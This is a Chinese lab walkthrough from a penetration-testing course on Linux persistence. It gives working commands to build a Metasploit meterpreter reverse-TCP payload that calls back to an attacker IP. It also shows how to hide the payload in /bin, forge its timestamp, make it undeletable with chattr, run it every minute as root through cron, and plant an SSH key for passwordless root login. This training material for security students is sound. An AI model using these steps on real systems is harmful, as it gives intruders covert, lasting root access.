---
title: "Linux 权限维持"
date: 2026-05-18T09:00:00+08:00
categories: ["渗透测试"]
tags: ["渗透测试", "权限维持"]
description: "通过使用Metasploit生成反向Tcp连接的Linux可执行文件，分别对该文件进行伪造时间戳、隐藏文件、锁定文件和计划任务添加，同时添加root用户免密钥登录，了解并掌握Linux权限维持技术。"
---

## 【实验目的】

通过使用Metasplolit生成反向Tcp连接的Linux可执行文件，分别对该文件进行伪造时间戳、隐藏文件、锁定文件和计划任务添加，同时添加root用户免密钥登录，了解并掌握Linux权限维持技术。

## 【知识点】

Linux权限维持

## 【实验原理】

Linux权限维持是指在Linux系统中，如何保持和管理文件和目录的权限设置，以确保系统的安全性和稳定性。在Linux中，每个文件和目录都有一组权限，用于控制对其的访问和操作。这些权限包括读取（r）、写入（w）和执行（x）权限，分别表示对文件或目录的读取、写入和执行操作的权限。

touch指令是在Linux/Unix系统中经常使用的命令，它的主要功能是用来更新访问时间和修改时间，或者创建一个新的空文件。当一个文件不存在时，它将会创建一个新文件。如果文件已经存在，touch命令将会更新文件的时间戳。除此之外，touch指令还可以修改文件的访问和修改时间，让它们匹配其他文件的访问和修改时间。

chattr命令来自于英文词组“chang attribute”的缩写，其功能是用于更改文件隐藏属性。常用的ls命令仅能能够查看到文件的一般权限、特殊权限、SELinux安全上下文与是否有FACL访问控制列表的情况，且无法查看到文件隐藏属性。

cron的配置文件位于/etc/crontab和/etc/cron.d/目录下，以及用户个人的crontab文件。每个用户可以使用crontab -e命令编辑个人的任务计划。

cron使用称为cron表达式的特定格式来指定任务执行时间。一个标准的cron表达式有5个字段，分别表示分钟、小时、日期、月份和星期。

ssh无密码登录要使用公钥与私钥。linux下可以用ssh-keygen生成公钥/私钥，即利用密钥认证登录。

## 【软件工具】

- 服务器：Centos 7 1台；防火墙 1台；Kali Linux 1台；
- 交换机/路由：交换机 2台；路由器 1台；
- 软件：Metasploit。

## 【实验拓扑】

![Linux 权限维持：【实验拓扑】 配图 1](/images/security/sec-a708a900fd2a.webp)

## 【实验预期】

1.生成Metasploit反向TCP连接的Linux可执行文件
2.修改shell文件的时间戳
3.隐藏文件和锁定文件
4.添加计划任务
5.添加root用户免密钥登录

## 【实验步骤】

### 1.生成Metasploit反向TCP连接的Linux可执行文件

#### （1）登录攻击机1-kali Linux

单击上方菜单栏中的【环境申请】按钮启动实验拓扑，选择拓扑图中左上方的【攻击机1-kali Linux】，按右键，在弹出的菜单中选择【控制台】，登录【攻击机1-kali Linux】界面，如下图所示。

![Linux 权限维持：（1）登录攻击机1-kali Linux 配图 2](/images/security/sec-a708a900fd2a.webp)

#### （2）生成Metasploit反向TCP连接的Linux可执行文件

登录攻击机1-kali Linux界面，右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开攻击机1-kali Linux终端，如下图所示。

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 3](/images/security/sec-6beac2af503f.webp)

在攻击机1-kali Linux终端中以下命令并按下回车，在桌面生成Windows反向连接Shell木马，如下图所示。

```
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=67.220.91.30 LPORT=4444 -f elf -a x64 >shell
```

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 4](/images/security/sec-9e2bfdb26d51.webp)

> 注：以下为msfvenom命令参数详解：
> -p ：指定使用的payload为linux 64位的反向TCP连接。
> LHOST： 指定本机监听IP。
> LPORT ：指定本机监听端口。
> -a :指定为64位的程序
> -f 指定为elf，并生成名为shell。

输入`msfconsole`命令并按下回车键，进入Metasploit控制台界面，如下图所示。

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 5](/images/security/sec-e1643a51a96a.webp)

用use参数选择指定模块，输入以下命令选择指定监听模块并按下回车，进入该模块如下图所示。

```
use exploit/multi/handler
```

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 6](/images/security/sec-152758edc426.webp)

使用【option】或【show option】命令显示需填写的参数选项，本实验以【option】命令为例子输入命令并按下回车，本模块默认使用的payload为【generic/shell_reverse_tcp】，而本实验使用payload的是`linux/x64/meterpreter/reverse_tcp`，如下图所示。

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 7](/images/security/sec-f3f843a525f2.webp)

输入以下命令并按回车，使用set命令，更改payload为linux/x64/meterpreter/reverse_tcp，如下图所示。

```
set payload linux/x64/meterpreter/reverse_tcp
```

输入以下命令并按回车，使用set命令设置本机监听IP，如下图所示。

```
set LHOST 67.220.91.30
```

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 8](/images/security/sec-968f027d424a.webp)

使用options命令，查看是否已设置正确，如下图所示。

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 9](/images/security/sec-aa8f352a0407.webp)

输入run命令并按回车，开启监听，如下图所示。

![Linux 权限维持：（2）生成Metasploit反向TCP连接的Linux可执行文件 配图 10](/images/security/sec-3895cbac36c9.webp)

#### （3）上传shell文件

再次右键桌面，弹出的菜单栏中选择【Open Terminal Here】，打开攻击机1-kali Linux终端，如下图所示。

![Linux 权限维持：（3）上传shell文件 配图 11](/images/security/sec-6beac2af503f.webp)

输入以下命令并按回车，使用scp命令由test用户上传桌面的shell文件至使用202.1.10.57的/bin目录，同时使用如下图所示。

```
scp shell test@202.1.10.57:/bin
```

![Linux 权限维持：（3）上传shell文件 配图 12](/images/security/sec-fdde23eb7180.webp)

> 注：由第六单元的6.2子任务，利用SUID方式提权添加test用户为root权限，密码为Com.1234。

输入以下命令并按下回车，远程连接目标服务器的SSH，202.1.10.57服务器ssh用户名为【test】，密码为【Com.1234】。如下图所示。

```
ssh test@202.1.10.57
```

![Linux 权限维持：（3）上传shell文件 配图 13](/images/security/sec-69535ea91def.webp)

### 2.修改shell文件的时间戳

登录后，使用cd命令进入/bin目录，输入以下命令并按回车，查看/bin目录内的文件时间戳，可看到a2p文件的时间戳为2017年，如下图所示。

```
ls -al .
```

![Linux 权限维持：2.修改shell文件的时间戳 配图 14](/images/security/sec-91c55e58107a.webp)

输入以下命令并按回车，查看/bin目录内的shell文件时间戳（以实际上传的文件为准），如下图所示。

```
ls -al shell
```

![Linux 权限维持：2.修改shell文件的时间戳 配图 15](/images/security/sec-c4c4d283bffd.webp)

输入以下命令并按回车，使用touch命令将a2p文件的修改时间和访问时间更新到shell文件上，如下图所示。

```
touch -r a2p shell
```

![Linux 权限维持：2.修改shell文件的时间戳 配图 16](/images/security/sec-aad35b2d8d8a.webp)

输入以下命令并按回车，查看/bin目录内的shell文件时间戳已更新至2017年，如下图所示。

```
ls -al shell
```

![Linux 权限维持：2.修改shell文件的时间戳 配图 17](/images/security/sec-578b15274f43.webp)

输入以下命令并按回车，使用chmod命令赋予shell文件可执行权限，查看/bin目录内的shell，如下图所示。

```
chmod +x shell
ls -al shell
```

![Linux 权限维持：2.修改shell文件的时间戳 配图 18](/images/security/sec-edbbdeb85179.webp)

### 3.隐藏文件和锁定文件

输入以下命令并按回车，使用ls命令可查看到shell文件，如下图所示。

```
ls|grep shell
```

![Linux 权限维持：3.隐藏文件和锁定文件 配图 19](/images/security/sec-33022070e9f3.webp)

输入以下命令并按回车，mv命令将shell文件重命名为【.shell】文件，当使用【ls|grep shell】命令时可发现无法看到shell文件，现已隐藏shell文件，如下图所示。

```
mv shell .shell
```

![Linux 权限维持：3.隐藏文件和锁定文件 配图 20](/images/security/sec-86dfd5637c4f.webp)

输入以下命令并按回车，chattr命令锁定shell，尝试使用rm命令删除文件，可发现shell文件无法删除，如下图所示。

```
chattr +i .shell
rm -rf .shell
```

![Linux 权限维持：3.隐藏文件和锁定文件 配图 21](/images/security/sec-867a1b8b7fe7.webp)

> 注：以下为chattr命令参数详解：
> a=让文件或目录仅供附加用途。
> b=不更新文件或目录的最后存取时间。
> c=将文件或目录压缩后存放。
> d=将文件或目录排除在倾倒操作之外。
> i=不得任意更动文件或目录。
> s=保密性删除文件或目录。
> S=即时更新文件或目录。
> u=预防意外删除。

### 4.添加计划任务

输入以下命令并按下回车键，使用vi命令创建并编辑`/etc/crontab`计划任务，如下图所示。

```
vi /etc/crontab
```

![Linux 权限维持：4.添加计划任务 配图 22](/images/security/sec-83748d673b1d.webp)

输入以下命令并按下回车键，按【i】键启用编辑模式，在文件末尾处并输入以下内容，使每1分钟执行`.shell`一次，即每一分钟反向连接TCP发送请求到攻击机1-Kali linux，如下图所示。

```
*/1 * * * *  root /bin/.shell
```

![Linux 权限维持：4.添加计划任务 配图 23](/images/security/sec-5b9e2cc48884.webp)

编辑完成后，按下【Esc】键，退出编辑模式，输入 【:wq!】 命令并按下回车键，保存并退出文件编辑模式，如下图所示。

![Linux 权限维持：4.添加计划任务 配图 24](/images/security/sec-924549c78d96.webp)

输入以下命令并按下回车键，生效计划任务，如下图所示。

```
crontab /etc/crontab
```

![Linux 权限维持：4.添加计划任务 配图 25](/images/security/sec-361cc8a6203d.webp)

回到Metasplioit控制界面，等待一分钟左右时间，返回一个session会话， 如下图所示。

![Linux 权限维持：4.添加计划任务 配图 26](/images/security/sec-4c42e7caca5b.webp)

### 5.添加root用户免密钥登录

新建终端并输入ssh-keygen命令并一直按回车，如下图所示。

![Linux 权限维持：5.添加root用户免密钥登录 配图 27](/images/security/sec-57def7234589.webp)

切换回目标服务器终端窗口，并使用cat命令查看root/.ssh/id_rsa.pub文件内容，如下图所示。

![Linux 权限维持：5.添加root用户免密钥登录 配图 28](/images/security/sec-4a755a24dfa0.webp)

输入以下命令，在root用户目录下新建【.ssh】文件夹，如下图所示。

```
mkdir /root/.ssh
```

![Linux 权限维持：5.添加root用户免密钥登录 配图 29](/images/security/sec-dd268ecaecd6.webp)

使用scp命令上传本地的/root/.ssh/id_rsa.pub文件，上传至目标服务器的/root/.ssh/目录下，并以authorized_keys名称命名，如下图所示。

```
scp /root/.ssh/id_rsa.pub test@202.1.10.57:~/.ssh/authorized_keys
```

![Linux 权限维持：5.添加root用户免密钥登录 配图 30](/images/security/sec-4a142582eb1f.webp)

切换回目标服务器终端窗口，并使用cat命令查看`/root/.ssh/authorized_keys`文件内容，即查看~/.ssh/authorized_keys文件，如下图所示。

![Linux 权限维持：5.添加root用户免密钥登录 配图 31](/images/security/sec-7b14493b153f.webp)

输入以下命令，对【.ssh】文件夹和【.ssh】文件夹的【authorized_keys】文件修复权限，如下图所示。

```
chmod 600 ~/.ssh/authorized_keys
chmod 700 ~/.ssh
```

![Linux 权限维持：5.添加root用户免密钥登录 配图 32](/images/security/sec-b66910072826.webp)

新建终端输入以下命令并按下回车，远程连接目标服务器的SSH，202.1.10.57服务器ssh用户名为【root】，密码不需要输入，即可免密钥登录，如下图所示。

```
ssh root@202.1.10.57
```

![Linux 权限维持：5.添加root用户免密钥登录 配图 33](/images/security/sec-8ee018ed3cb4.webp)

## 【实验结论】

通过上述操作，使用Metasplolit生成反向Tcp连接的Linux可执行文件，分别对该文件进行伪造时间戳、隐藏文件、锁定文件和计划任务添加，同时添加root用户免密钥登录，了解并掌握Linux权限维持技术，符合实验预期。
